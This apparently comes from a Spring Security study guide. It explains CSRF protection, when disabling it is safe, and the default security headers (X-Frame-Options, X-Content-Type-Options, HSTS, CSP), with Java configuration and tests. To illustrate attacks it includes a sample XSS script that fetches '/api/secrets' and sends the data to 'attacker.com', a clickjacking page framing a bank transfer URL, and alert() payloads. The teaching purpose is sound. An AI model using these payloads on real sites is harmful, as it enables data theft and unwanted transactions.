| Aspect | Details |
|--------|---------|
| **What is CSRF** | Attack forcing user to execute unwanted actions on authenticated site |
| **How it works** | Malicious site submits form to trusted site using user's cookies |
| **Spring Protection** | Synchronizer token pattern (token in form + session) |
| **Token Storage** | Session (default) or Cookie (for JavaScript) |
| **When to Disable** | Stateless REST APIs with JWT/OAuth |
| **When Critical** | Form-based, session-based applications |
| **HTTP Methods Protected** | POST, PUT, DELETE, PATCH (not GET) |

---

### 22. When should you disable CSRF protection and why is it disabled by default for stateless applications?

**CSRF Protection Requirements:**

CSRF attacks exploit browser behavior where cookies are automatically sent with requests. Protection is needed when:
- Application uses cookies for authentication
- Application maintains server-side session state
- Browser can be tricked into making authenticated requests

```mermaid
graph TD
    A{Application Type} --> B[Session-based<br/>Cookie Auth]
    A --> C[Stateless<br/>Token Auth]
    
    B --> D[CSRF Protection<br/>REQUIRED]
    C --> E[CSRF Protection<br/>NOT NEEDED]
    
    D --> F[Browser auto-sends cookies]
    D --> G[Session stored server-side]
    D --> H[Vulnerable to CSRF]
    
    E --> I[Token in Authorization header]
    E --> J[No automatic sending]
    E --> K[Not vulnerable to CSRF]
    
    style D fill:#f44336
    style E fill:#4caf50
```

**When to Disable CSRF:**

### 1. Stateless REST APIs with JWT/OAuth

```java
@Bean
@Order(1)
public SecurityFilterChain apiFilterChain(HttpSecurity http) throws Exception {
    http
        .securityMatcher("/api/**")
        .csrf(csrf -> csrf.disable())  // Safe to disable
        .sessionManagement(session -> 
            session.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .authorizeHttpRequests(auth -> auth
            .anyRequest().authenticated()
        );
    
    return http.build();
}
```

**Why it's safe:**
```javascript
// Token must be explicitly added to request
fetch('/api/data', {
  headers: {
    'Authorization': 'Bearer ' + token  // Explicit token
  }
});

// Attacker's site CANNOT:
// 1. Access token (Same-Origin Policy)
// 2. Make browser send Authorization header automatically
// 3. Execute CSRF attack
```

### 2. Public APIs (No Authentication)

```java
http
    .securityMatcher("/public/**")
    .csrf(csrf -> csrf.disable())
    .authorizeHttpRequests(auth -> auth.anyRequest().permitAll());
```

### 3. Non-Browser Clients (Mobile Apps, CLI Tools)

```java
// API for mobile apps
http
    .securityMatcher("/mobile/**")
    .csrf(csrf -> csrf.disable());
```

### 4. Server-to-Server Communication

```java
// Webhooks, microservices
http
    .securityMatcher("/webhooks/**")
    .csrf(csrf -> csrf.disable());
```

---

**When to KEEP CSRF Protection:**

### 1. Form-based Authentication

```java
@Bean
public SecurityFilterChain webFilterChain(HttpSecurity http) throws Exception {
    http
        .formLogin(Customizer.withDefaults())
        .csrf(Customizer.withDefaults())  // MUST keep enabled
        .authorizeHttpRequests(auth -> auth
            .anyRequest().authenticated()
        );
    
    return http.build();
}
```

### 2. Cookie-based Authentication

```java
// Session authentication
http
    .httpBasic(Customizer.withDefaults())
    .csrf(Customizer.withDefaults());  // Keep enabled
```

### 3. Any Session-based Application

```java
http
    .sessionManagement(session -> 
        session.sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED))
    .csrf(Customizer.withDefaults());  // Must have CSRF
```

---

**Why Stateless Apps Don't Need CSRF:**

```mermaid
sequenceDiagram
    participant Evil as Evil Site
    participant Browser
    participant API
    
    Note over Evil,API: JWT/Token-based (No CSRF vulnerability)
    
    Evil->>Browser: Load malicious page
    Browser->>Browser: No JWT token available<br/>(stored in JS variable, not cookie)
    Browser->>API: POST /transfer<br/>No Authorization header
    API-->>Browser: 401 Unauthorized<br/>No valid token
    
    Note over Evil,API: Cookie-based (CSRF vulnerable)
    
    Evil->>Browser: Load malicious page
    Browser->>API: POST /transfer<br/>Cookie: SESSION=abc123<br/>(automatically sent!)
    API-->>Browser: 200 OK<br/>❌ Attack succeeds without CSRF protection
```

**Key Differences:**

| Authentication Type | Cookie Auto-sent? | CSRF Risk | Protection Needed? |
|---------------------|-------------------|-----------|-------------------|
| Session Cookie | ✅ Yes | ✅ High | ✅ Required |
| JWT in Cookie | ✅ Yes | ✅ High | ✅ Required |
| JWT in Header | ❌ No | ❌ None | ❌ Not needed |
| OAuth Token in Header | ❌ No | ❌ None | ❌ Not needed |

---

**Mixed Application Example:**

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {
    
    // API endpoints (stateless, no CSRF)
    @Bean
    @Order(1)
    public SecurityFilterChain apiChain(HttpSecurity http) throws Exception {
        http
            .securityMatcher("/api/**")
            .csrf(csrf -> csrf.disable())  // Safe
            .sessionManagement(session -> 
                session.sessionCreationPolicy(SessionCreationPolicy.STATELESS));
        
        return http.build();
    }
    
    // Web application (session-based, needs CSRF)
    @Bean
    @Order(2)
    public SecurityFilterChain webChain(HttpSecurity http) throws Exception {
        http
            .csrf(Customizer.withDefaults())  // Required!
            .formLogin(Customizer.withDefaults())
            .sessionManagement(session -> 
                session.sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED));
        
        return http.build();
    }
}
```

---

**Common Mistake - JWT in Cookie:**

```java
// ❌ WRONG: JWT stored in cookie, CSRF disabled
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .csrf(csrf -> csrf.disable())  // Dangerous!
        .addFilterBefore(jwtCookieFilter, 
            UsernamePasswordAuthenticationFilter.class);
    
    return http.build();
}

public class JwtCookieFilter extends OncePerRequestFilter {
    @Override
    protected void doFilterInternal(HttpServletRequest request,
                                    HttpServletResponse response,
                                    FilterChain chain) {
        // Reads JWT from cookie
        String token = getCookieValue(request, "JWT_TOKEN");
        // ❌ Vulnerable to CSRF! Browser auto-sends cookie
    }
}

// ✅ CORRECT: Keep CSRF protection if using cookies
http
    .csrf(Customizer.withDefaults())  // Keep enabled
    .addFilterBefore(jwtCookieFilter, 
        UsernamePasswordAuthenticationFilter.class);
```

---

**Best Practices:**

1. **Default to Enabled**: Only disable CSRF if you're certain it's safe
2. **Stateless = No CSRF**: JWT/OAuth in headers don't need CSRF protection
3. **Cookies = CSRF Risk**: Any cookie-based auth needs CSRF protection
4. **Document Decisions**: Clearly document why CSRF is disabled
5. **Review Regularly**: Re-evaluate CSRF settings when auth changes

---

### 23. What security headers does Spring Security add by default and why are they important?

Spring Security automatically adds several security headers to HTTP responses to protect against common web vulnerabilities.

```mermaid
graph TD
    A[Spring Security<br/>Security Headers] --> B[X-Content-Type-Options]
    A --> C[X-Frame-Options]
    A --> D[X-XSS-Protection]
    A --> E[Strict-Transport-Security]
    A --> F[Cache-Control]
    A --> G[Content-Security-Policy]
    
    B --> B1[Prevents MIME sniffing]
    C --> C1[Prevents clickjacking]
    D --> D1[XSS protection legacy]
    E --> E1[Enforces HTTPS]
    F --> F1[Prevents caching sensitive data]
    G --> G1[Controls resource loading]
    
    style A fill:#2196f3
    style B fill:#4caf50
    style C fill:#4caf50
    style D fill:#ff9800
    style E fill:#4caf50
    style F fill:#4caf50
    style G fill:#4caf50
```

**Default Headers Configuration:**

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .headers(headers -> headers
            // All enabled by default
            .contentTypeOptions(Customizer.withDefaults())
            .xssProtection(Customizer.withDefaults())
            .cacheControl(Customizer.withDefaults())
            .frameOptions(Customizer.withDefaults())
            .httpStrictTransportSecurity(Customizer.withDefaults())
        );
    
    return http.build();
}
```

---

### 1. X-Content-Type-Options: nosniff

**Purpose**: Prevents MIME-type sniffing

**What it prevents:**
```http
<!-- Without header -->
Response: Content-Type: text/plain
Browser thinks: "This looks like HTML, I'll treat it as HTML"
Result: XSS vulnerability

<!-- With header -->
X-Content-Type-Options: nosniff
Browser: "I'll strictly follow the Content-Type header"
Result: File treated as text/plain only
```

**Attack Example Without Header:**
```java
// Vulnerable endpoint
@GetMapping("/user-input")
public String getUserInput(@RequestParam String input) {
    return input;  // Content-Type: text/plain
}

// Attacker sends: ?input=<script>alert('XSS')</script>
// Without nosniff: Browser executes script
// With nosniff: Browser treats as plain text
```

**Configuration:**
```java
http
    .headers(headers -> headers
        .contentTypeOptions(contentType -> 
            contentType.disable())  // Don't disable!
    );
```

---

### 2. X-Frame-Options: DENY

**Purpose**: Prevents clickjacking attacks

**What it prevents:**
```html
<!-- Attacker's site: evil.com -->
<iframe src="https://bank.com/transfer">
  <!-- User can't see the real content -->
  <!-- Transparent layer tricks user into clicking -->
</iframe>
```

```mermaid
graph TD
    A[Clickjacking Attack] --> B[Evil Site: evil.com]
    B --> C[Visible: Fake content<br/>'Click to win iPhone']
    B --> D[Hidden: iframe bank.com/transfer]
    D --> E[User clicks<br/>Actually clicking bank button]
    E --> F[Money transferred!]
    
    G[With X-Frame-Options: DENY] --> H[Browser refuses to load<br/>bank.com in iframe]
    H --> I[Attack prevented]
    
    style F fill:#f44336
    style I fill:#4caf50
```

**Configuration Options:**
```java
http
    .headers(headers -> headers
        .frameOptions(frame -> frame
            .deny()  // Cannot be framed at all (default)
            // OR
            .sameOrigin()  // Can only be framed by same origin
        )
    );

// For applications that need to be embedded
http
    .headers(headers -> headers
        .frameOptions(frame -> frame.disable())
    );
```

**Modern Alternative - Content-Security-Policy:**
```java
http
    .headers(headers -> headers
        .contentSecurityPolicy(csp -> csp
            .policyDirectives("frame-ancestors 'none'")  // Same as DENY
            // OR
            .policyDirectives("frame-ancestors 'self'")  // Same as SAMEORIGIN
        )
    );
```

---

### 3. X-XSS-Protection: 1; mode=block

**Purpose**: Enables browser's XSS filter (legacy)

**Note**: Deprecated in modern browsers, but still included for older browsers.

```java
// Default behavior
X-XSS-Protection: 1; mode=block

// 1 = Enable XSS filtering
// mode=block = Block page if XSS detected (don't sanitize)
```

**Better approach - Content Security Policy:**
```java
http
    .headers(headers -> headers
        .contentSecurityPolicy(csp -> csp
            .policyDirectives("script-src 'self'")  // Better XSS protection
        )
    );
```

---

### 4. Strict-Transport-Security (HSTS)

**Purpose**: Forces browser to use HTTPS

```http
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
```

**What it prevents:**
```mermaid
sequenceDiagram
    participant User
    participant Browser
    participant Attacker
    participant Server
    
    Note over User,Server: Without HSTS
    User->>Browser: Type "bank.com"
    Browser->>Server: http://bank.com
    Attacker->>Attacker: Intercepts HTTP request
    Attacker->>Browser: Redirect to fake site
    
    Note over User,Server: With HSTS
    User->>Browser: Type "bank.com"
    Browser->>Browser: HSTS policy: must use HTTPS
    Browser->>Server: https://bank.com (secure)
    Note right of Attacker: Cannot intercept HTTPS
```

**Configuration:**
```java
http
    .headers(headers -> headers
        .httpStrictTransportSecurity(hsts -> hsts
            .maxAgeInSeconds(31536000)  // 1 year
            .includeSubDomains(true)    // Apply to subdomains
            .preload(true)              // Eligible for browser preload list
        )
    );

// Only enabled over HTTPS automatically
```

**Preload List:**
```java
// To get your site on browser's HSTS preload list:
// 1. Configure HSTS with preload directive
// 2. Submit to https://hstspreload.org/
// 3. Browsers will ALWAYS use HTTPS (even first visit)
```

---

### 5. Cache-Control

**Purpose**: Prevents caching of sensitive data

```http
Cache-Control: no-cache, no-store, max-age=0, must-revalidate
Pragma: no-cache
Expires: 0
```

**What it prevents:**
- Sensitive data cached in browser
- Cached data accessible after logout
- Shared computer security issues

```java
// Customize cache control
http
    .headers(headers -> headers
        .cacheControl(cache -> cache.disable())  // Allow caching
        // OR customize
        .cacheControl(cache -> cache
            // Custom cache control
        )
    );

// Disable for static resources
@Configuration
public class WebConfig implements WebMvcConfigurer {
    
    @Override
    public void addResourceHandlers(ResourceHandlerRegistry registry) {
        registry
            .addResourceHandler("/static/**")
            .addResourceLocations("classpath:/static/")
            .setCacheControl(CacheControl.maxAge(365, TimeUnit.DAYS));
    }
}
```

---

### 6. Content-Security-Policy (CSP)

**Purpose**: Controls which resources can be loaded

**Not enabled by default** - must be configured explicitly.

```java
http
    .headers(headers -> headers
        .contentSecurityPolicy(csp -> csp
            .policyDirectives(
                "default-src 'self'; " +
                "script-src 'self' https://trusted-cdn.com; " +
                "style-src 'self' 'unsafe-inline'; " +
                "img-src 'self' data: https:; " +
                "font-src 'self' data:; " +
                "connect-src 'self' https://api.example.com; " +
                "frame-ancestors 'none'"
            )
        )
    );
```

**CSP Directives:**

```java
// Strict policy (most secure)
String strictPolicy = 
    "default-src 'none'; " +           // Block everything by default
    "script-src 'self'; " +             // Only our scripts
    "style-src 'self'; " +              // Only our stylesheets
    "img-src 'self'; " +                // Only our images
    "font-src 'self'; " +               // Only our fonts
    "connect-src 'self'; " +            // Only our APIs
    "frame-ancestors 'none'";           // Can't be framed

// Moderate policy (common for SPAs)
String moderatePolicy = 
    "default-src 'self'; " +
    "script-src 'self' 'unsafe-eval'; " +  // Allow eval (for some frameworks)
    "style-src 'self' 'unsafe-inline'; " + // Allow inline styles
    "img-src 'self' data: https:; " +      // Allow external images
    "connect-src 'self' https://api.example.com";

// Report-only mode (testing)
http
    .headers(headers -> headers
        .contentSecurityPolicy(csp -> csp
            .policyDirectives(strictPolicy)
            .reportOnly()  // Don't enforce, just report violations
        )
    );
```

**CSP Violation Reporting:**
```java
String policyWithReporting = 
    "default-src 'self'; " +
    "report-uri /csp-violation-report; " +
    "report-to csp-endpoint";

@PostMapping("/csp-violation-report")
public ResponseEntity<Void> handleCspViolation(@RequestBody String report) {
    log.warn("CSP Violation: {}", report);
    // Store in database, send alert, etc.
    return ResponseEntity.ok().build();
}
```

---

### 7. Referrer-Policy

**Purpose**: Controls how much referrer information is sent

```java
http
    .headers(headers -> headers
        .referrerPolicy(referrer -> referrer
            .policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN)
        )
    );
```

**Policy Options:**
```java
// no-referrer: Never send referrer
.policy(ReferrerPolicy.NO_REFERRER)

// same-origin: Send referrer for same-origin requests only
.policy(ReferrerPolicy.SAME_ORIGIN)

// strict-origin: Send origin only, never on HTTP→HTTPS downgrade
.policy(ReferrerPolicy.STRICT_ORIGIN)

// strict-origin-when-cross-origin: Full URL for same-origin, origin only for cross-origin
.policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN)
```

---

### 8. Permissions-Policy (formerly Feature-Policy)

**Purpose**: Controls browser features

```java
http
    .headers(headers -> headers
        .permissionsPolicy(permissions -> permissions
            .policy("geolocation=(self), camera=(), microphone=()")
        )
    );
```

**Common Permissions:**
```java
String policy = 
    "geolocation=(self 'https://maps.example.com'), " +  // Allow geolocation
    "camera=(), " +                    // Disable camera
    "microphone=(), " +                // Disable microphone
    "payment=(self), " +               // Allow payment API
    "usb=(), " +                       // Disable USB access
    "accelerometer=(), " +             // Disable sensors
    "autoplay=(self)";                 // Control autoplay
```

---

**Complete Security Headers Configuration:**

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .headers(headers -> headers
                // Content Type Options
                .contentTypeOptions(Customizer.withDefaults())
                
                // Frame Options (clickjacking protection)
                .frameOptions(frame -> frame.sameOrigin())
                
                // XSS Protection (legacy)
                .xssProtection(xss -> xss
                    .headerValue(XXssProtectionHeaderWriter.HeaderValue.ENABLED_MODE_BLOCK)
                )
                
                // HSTS (force HTTPS)
                .httpStrictTransportSecurity(hsts -> hsts
                    .maxAgeInSeconds(31536000)
                    .includeSubDomains(true)
                    .preload(true)
                )
                
                // Cache Control
                .cacheControl(Customizer.withDefaults())
                
                // Content Security Policy
                .contentSecurityPolicy(csp -> csp
                    .policyDirectives(
                        "default-src 'self'; " +
                        "script-src 'self' 'unsafe-inline' https://cdn.example.com; " +
                        "style-src 'self' 'unsafe-inline'; " +
                        "img-src 'self' data: https:; " +
                        "font-src 'self' data:; " +
                        "frame-ancestors 'self'; " +
                        "form-action 'self'"
                    )
                )
                
                // Referrer Policy
                .referrerPolicy(referrer -> referrer
                    .policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN)
                )
                
                // Permissions Policy
                .permissionsPolicy(permissions -> permissions
                    .policy("geolocation=(self), camera=(), microphone=()")
                )
            );
        
        return http.build();
    }
}
```

---

**Testing Security Headers:**

```java
@SpringBootTest
@AutoConfigureMockMvc
class SecurityHeadersTest {
    
    @Autowired
    private MockMvc mockMvc;
    
    @Test
    void testSecurityHeaders() throws Exception {
        mockMvc.perform(get("/"))
            .andExpect(status().isOk())
            .andExpect(header().string("X-Content-Type-Options", "nosniff"))
            .andExpect(header().string("X-Frame-Options", "DENY"))
            .andExpect(header().string("X-XSS-Protection", "1; mode=block"))
            .andExpect(header().exists("Cache-Control"))
            .andExpect(header().exists("Strict-Transport-Security"));
    }
}
```

**Browser DevTools Check:**
```javascript
// Open browser DevTools → Network tab
// Select any request
// Check Response Headers section

// Should see:
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
X-XSS-Protection: 1; mode=block
Strict-Transport-Security: max-age=31536000; includeSubDomains
Cache-Control: no-cache, no-store, max-age=0, must-revalidate
Content-Security-Policy: default-src 'self'
```

---

**Summary Table:**

| Header | Default | Purpose | Disable Impact |
|--------|---------|---------|----------------|
| X-Content-Type-Options | Enabled | Prevent MIME sniffing | XSS vulnerability |
| X-Frame-Options | DENY | Prevent clickjacking | Clickjacking attacks |
| X-XSS-Protection | Enabled | Legacy XSS filter | Minimal (deprecated) |
| Strict-Transport-Security | Enabled | Force HTTPS | Man-in-middle attacks |
| Cache-Control | Enabled | Prevent sensitive caching | Data exposure |
| Content-Security-Policy | Disabled | Control resource loading | XSS, injection attacks |

---

### 24. Explain X-Frame-Options, X-Content-Type-Options, and Content-Security-Policy headers

These three headers are critical for preventing common web security vulnerabilities.

### X-Frame-Options

**Purpose**: Prevents your site from being loaded in an iframe (clickjacking protection)

```mermaid
graph TD
    A[X-Frame-Options Values] --> B[DENY]
    A --> C[SAMEORIGIN]
    A --> D[ALLOW-FROM uri deprecated]
    
    B --> E[Cannot be framed<br/>by ANY site]
    C --> F[Can be framed<br/>only by SAME origin]
    D --> G[Use CSP instead]
    
    H[Clickjacking Attack] --> I[Attacker's site]
    I --> J[Transparent iframe<br/>loading victim site]
    J --> K[User clicks<br/>Actually interacting<br/>with victim site]
    
    L[With X-Frame-Options: DENY] --> M[Browser blocks iframe]
    M --> N[Attack prevented]
    
    style E fill:#f44336
    style F fill:#ff9800
    style N fill:#4caf50
```

**Configuration:**
```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .headers(headers -> headers
            .frameOptions(frame -> frame
                // Option 1: DENY (most secure, default)
                .deny()
                // Cannot be framed by anyone
                
                // Option 2: SAMEORIGIN
                // .sameOrigin()
                // Can only be framed by same origin
            )
        );
    
    return http.build();
}
```

**Real-world Examples:**

```java
// Banking application (highest security)
http
    .headers(headers -> headers
        .frameOptions(frame -> frame.deny())
    );

// Dashboard that needs embedding within same site
http
    .headers(headers -> headers
        .frameOptions(frame -> frame.sameOrigin())
    );

// Widget that must be embeddable (be cautious!)
http
    .headers(headers -> headers
        .frameOptions(frame -> frame.disable())
    );
// Better: Use CSP frame-ancestors instead
```

**Clickjacking Attack Example:**

```html
<!-- Attacker's site: evil.com -->
<!DOCTYPE html>
<html>
<head>
    <style>
        #victim-frame {
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            opacity: 0;  /* Invisible! */
            z-index: 2;
        }
        #fake-content {
            position: absolute;
            top: 0;
            left: 0;
            z-index: 1;
        }
    </style>
</head>
<body>
    <!-- What user sees -->
    <div id="fake-content">
        <h1>Click here to win $1000!</h1>
        <button>Click me!</button>
    </div>
    
    <!-- What user actually clicks -->
    <iframe id="victim-frame" src="https://bank.com/transfer?amount=1000&to=attacker">
    </iframe>
    
    <!-- Without X-Frame-Options: Attack succeeds
         With X-Frame-Options: DENY: Browser blocks iframe -->
</body>
</html>
```

**Testing:**

```java
@Test
void testFrameOptions() throws Exception {
    mockMvc.perform(get("/"))
        .andExpect(header().string("X-Frame-Options", "DENY"));
}

// Try to embed in iframe
<iframe src="https://yoursite.com">
    <!-- If X-Frame-Options: DENY is set, browser shows error -->
    <!-- Console: "Refused to display in a frame because it set 'X-Frame-Options' to 'deny'" -->
</iframe>
```

---

### X-Content-Type-Options

**Purpose**: Prevents MIME type sniffing attacks

**The Problem:**
Browsers try to be "helpful" by guessing content type, even when server specifies something else.

```mermaid
graph TD
    A[Server Response] --> B[Content-Type: text/plain]
    B --> C{Without nosniff}
    B --> D{With nosniff}
    
    C --> E[Browser: Let me check the content]
    E --> F[Content looks like HTML]
    F --> G[Browser: I'll treat as HTML]
    G --> H[💀 XSS Attack Succeeds]
    
    D --> I[Browser: Must respect Content-Type]
    I --> J[Treat as text/plain only]
    J --> K[✅ XSS Attack Blocked]
    
    style H fill:#f44336
    style K fill:#4caf50
```

**MIME Sniffing Attack:**

```java
// Vulnerable endpoint
@GetMapping("/user-comment")
public ResponseEntity<String> getComment(@RequestParam Long id) {
    Comment comment = commentService.findById(id);
    
    return ResponseEntity
        .ok()
        .contentType(MediaType.TEXT_PLAIN)  // Says it's plain text
        .body(comment.getText());           // But contains HTML
}

// Attacker submits comment:
<script>
    fetch('/api/secrets').then(r => r.text()).then(data => {
        fetch('https://attacker.com?stolen=' + data);
    });
</script>

// Without X-Content-Type-Options: nosniff
// Browser thinks: "This text/plain looks like HTML"
// Browser executes: The script runs! ❌

// With X-Content-Type-Options: nosniff
// Browser: "Server said text/plain, I'll treat as text/plain"
// Browser displays: Raw text, doesn't execute ✅
```

**Configuration:**

```java
http
    .headers(headers -> headers
        .contentTypeOptions(Customizer.withDefaults())
        // Adds: X-Content-Type-Options: nosniff
        
        // To disable (not recommended)
        // .contentTypeOptions(contentType -> contentType.disable())
    );
```

**Real Attack Scenario:**

```java
// File upload endpoint
@PostMapping("/upload")
public ResponseEntity<String> upload(@RequestParam MultipartFile file) {
    String filename = file.getOriginalFilename();
    // Save file
    return ResponseEntity.ok("Uploaded: " + filename);
}

// Attacker uploads: "image.jpg" but content is actually JavaScript
Content-Disposition: form-data; name="file"; filename="image.jpg"
Content-Type: image/jpeg

<script>alert('XSS')</script>

// Later, when serving the file:
@GetMapping("/files/{filename}")
public ResponseEntity<byte[]> getFile(@PathVariable String filename) {
    byte[] content = fileService.read(filename);
    return ResponseEntity
        .ok()
        .contentType(MediaType.IMAGE_JPEG)  // Says JPEG
        .body(content);                      // Actually JavaScript
}

// Without nosniff: Browser might execute as JavaScript ❌
// With nosniff: Browser strictly treats as JPEG ✅
```

**Best Practices:**

```java
// Always set correct Content-Type
@GetMapping("/api/data")
public ResponseEntity<UserData> getData() {
    return ResponseEntity
        .ok()
        .contentType(MediaType.APPLICATION_JSON)  // Explicit
        .body(userData);
}

// For file downloads
@GetMapping("/download/{filename}")
public ResponseEntity<Resource> download(@PathVariable String filename) {
    Resource file = fileService.load(filename);
    
    return ResponseEntity
        .ok()
        .header(HttpHeaders.CONTENT_DISPOSITION, 
            "attachment; filename=\"" + filename + "\"")
        .contentType(MediaType.APPLICATION_OCTET_STREAM)  // Force download
        .body(file);
}
```

---

### Content-Security-Policy (CSP)

**Purpose**: Controls which resources can be loaded and from where

Most powerful security header - prevents XSS, clickjacking, and other injection attacks.

```mermaid
graph TD
    A[Content Security Policy] --> B[Script Sources]
    A --> C[Style Sources]
    A --> D[Image Sources]
    A --> E[Font Sources]
    A --> F[Connect Sources API]
    A --> G[Frame Sources]
    
    B --> B1[Prevent inline scripts]
    B --> B2[Allow specific domains]
    C --> C1[Control stylesheets]
    D --> D1[Control images]
    E --> E1[Control fonts]
    F --> F1[Control AJAX/WebSocket]
    G --> G1[Control iframes]
    
    H[Attack Attempt] --> I[Inject malicious script]
    I --> J{CSP Check}
    J -->|Not in whitelist| K[❌ Blocked by browser]
    J -->|In whitelist| L[✅ Allowed]
    
    style K fill:#f44336
    style L fill:#4caf50
```

**Basic Configuration:**

```java
http
    .headers(headers -> headers
        .contentSecurityPolicy(csp -> csp
            .policyDirectives("default-src 'self'")
        )
    );

// Generated header:
// Content-Security-Policy: default-src 'self'
```

**Common Directives:**

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    String cspPolicy = 
        // Default fallback for all resource types
        "default-src 'self'; " +
        
        // Scripts
        "script-src 'self' https://cdn.example.com https://ajax.googleapis.com; " +
        
        // Stylesheets
        "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; " +
        
        // Images
        "img-src 'self' data: https: blob:; " +
        
        // Fonts
        "font-src 'self' data: https://fonts.gstatic.com; " +
        
        // AJAX, WebSocket, EventSource
        "connect-src 'self' https://api.example.com wss://websocket.example.com; " +
        
        // <frame>, <iframe>, <embed>, <applet>
        "frame-src 'self' https://youtube.com; " +
        
        // <object>, <embed>, <applet>
        "object-src 'none'; " +
        
        // <base> tag
        "base-uri 'self'; " +
        
        // <form> submissions
        "form-action 'self'; " +
        
        // Parent can embed this page
        "frame-ancestors 'self'; " +
        
        // Block mixed content (HTTPS page loading HTTP resources)
        "block-all-mixed-content; " +
        
        // Upgrade HTTP to HTTPS
        "upgrade-insecure-requests";
    
    http
        .headers(headers -> headers
            .contentSecurityPolicy(csp -> csp
                .policyDirectives(cspPolicy)
            )
        );
    
    return http.build();
}
```

**CSP Special Keywords:**

```java
String policy = 
    // 'none' - Block all
    "object-src 'none'; " +
    
    // 'self' - Same origin only
    "default-src 'self'; " +
    
    // 'unsafe-inline' - Allow inline scripts/styles (avoid if possible!)
    "script-src 'self' 'unsafe-inline'; " +  // ⚠️ Weakens security
    
    // 'unsafe-eval' - Allow eval() (avoid if possible!)
    "script-src 'self' 'unsafe-eval'; " +    // ⚠️ Weakens security
    
    // 'nonce-{random}' - Allow specific inline scripts
    "script-src 'self' 'nonce-abc123'; " +
    
    // 'sha256-{hash}' - Allow specific inline scripts by hash
    "script-src 'self' 'sha256-xyz...'; " +
    
    // data: - Allow data: URLs
    "img-src 'self' data:; " +
    
    // blob: - Allow blob: URLs
    "img-src 'self' blob:; " +
    
    // https: - Allow any HTTPS URL
    "img-src https:";  // ⚠️ Very permissive
```

**Using Nonces (Recommended):**

```java
@Controller
public class PageController {
    
    @GetMapping("/")
    public String home(Model model, HttpServletResponse response) {
        // Generate random nonce
        String nonce = UUID.randomUUID().toString();
        
        // Set CSP header with nonce
        response.setHeader("Content-Security-Policy",
            "script-src 'self' 'nonce-" + nonce + "'");
        
        // Pass nonce to template
        model.addAttribute("nonce", nonce);
        return "home";
    }
}
```

```html
<!-- home.html -->
<!DOCTYPE html>
<html>
<head>
    <!-- ✅ Allowed: Has matching nonce -->
    <script th:attr="nonce=${nonce}">
        console.log('This script is allowed');
    </script>
    
    <!-- ❌ Blocked: No nonce -->
    <script>
        console.log('This script is blocked');
    </script>
    
    <!-- ✅ Allowed: External script from 'self' -->
    <script src="/js/app.js"></script>
</head>
<body>
    <h1>Secure Page</h1>
</body>
</html>
```

**Progressive CSP Approach:**

```java
// Level 1: Report-only mode (testing)
http
    .headers(headers -> headers
        .contentSecurityPolicy(csp -> csp
            .policyDirectives("default-src 'self'")
            .reportOnly()  // Don't enforce, just report violations
        )
    );

// Level 2: Basic policy
"default-src 'self'; img-src https:; script-src 'self'"

// Level 3: Stricter policy
"default-src 'self'; img-src 'self' data:; script-src 'self' 'nonce-{random}'"

// Level 4: Strictest policy
"default-src 'none'; script-src 'nonce-{random}'; style-src 'nonce-{random}'; img-src 'self'"
```

**CSP Violation Reporting:**

```java
String policyWithReporting = 
    "default-src 'self'; " +
    "script-src 'self' https://cdn.example.com; " +
    "report-uri /csp-report";  // Violations sent here

@PostMapping("/csp-report")
public ResponseEntity<Void> handleCspReport(
        @RequestBody String reportJson) {
    
    // Parse and log violation
    CSPViolationReport report = parseReport(reportJson);
    
    log.warn("CSP Violation: {} attempted to load {} from {}",
        report.getDocumentUri(),
        report.getBlockedUri(),
        report.getViolatedDirective());
    
    // Store in database for analysis
    cspViolationRepository.save(report);
    
    // Alert if critical violation
    if (isCritical(report)) {
        alertService.sendAlert(report);
    }
    
    return ResponseEntity.ok().build();
}

// Violation report format:
{
  "csp-report": {
    "document-uri": "https://example.com/page",
    "referrer": "",
    "violated-directive": "script-src 'self'",
    "effective-directive": "script-src",
    "original-policy": "default-src 'self'; script-src 'self'",
    "blocked-uri": "https://evil.com/malicious.js",
    "status-code": 200
  }
}
```

**Real-World Example - React SPA:**

```java
@Configuration
@EnableWebSecurity
public class ReactSecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        String cspPolicy = buildCspPolicy();
        
        http
            .headers(headers -> headers
                .contentSecurityPolicy(csp -> csp
                    .policyDirectives(cspPolicy)
                )
            );
        
        return http.build();
    }
    
    private String buildCspPolicy() {
        return String.join("; ",
            "default-src 'self'",
            "script-src 'self' 'unsafe-inline'",  // React needs inline
            "style-src 'self' 'unsafe-inline'",   // CSS-in-JS
            "img-src 'self' data: https:",
            "font-src 'self' data:",
            "connect-src 'self' https://api.example.com",
            "frame-ancestors 'none'",
            "base-uri 'self'",
            "form-action 'self'"
        );
    }
}
```

**Testing CSP:**

```java
@Test
void testContentSecurityPolicy() throws Exception {
    mockMvc.perform(get("/"))
        .andExpect(status().isOk())
        .andExpect(header().string("Content-Security-Policy", 
            containsString("default-src 'self'")));
}
```

**Browser DevTools:**
```javascript
// Open Console in browser
// When CSP blocks something, you'll see:
"Refused to load the script 'https://evil.com/bad.js' because it violates 
the following Content Security Policy directive: "script-src 'self'""

// Check CSP violations:
document.addEventListener('securitypolicyviolation', (e) => {
    console.log('CSP Violation:', {
        blockedURI: e.blockedURI,
        violatedDirective: e.violatedDirective,
        originalPolicy: e.originalPolicy
    });
});
```

---

**Summary Comparison:**

| Header | Purpose | Blocks | Complexity |
|--------|---------|--------|------------|
| **X-Frame-Options** | Prevent clickjacking | Iframes from other origins | Simple |
